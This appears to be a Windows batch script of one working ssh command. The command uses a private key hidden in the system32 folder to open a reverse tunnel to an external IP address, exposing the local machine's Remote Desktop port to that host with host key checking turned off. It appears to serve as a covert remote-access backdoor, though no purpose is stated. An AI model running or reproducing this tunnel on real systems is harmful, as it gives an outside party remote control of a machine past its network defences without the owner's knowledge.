@echo off
ssh -tt -vv -N -i C:\windows\system32\contoso -p 44328 -R 13389:localhost:3389 username@95.217.106.169 -C -o StrictHostKeyChecking=no
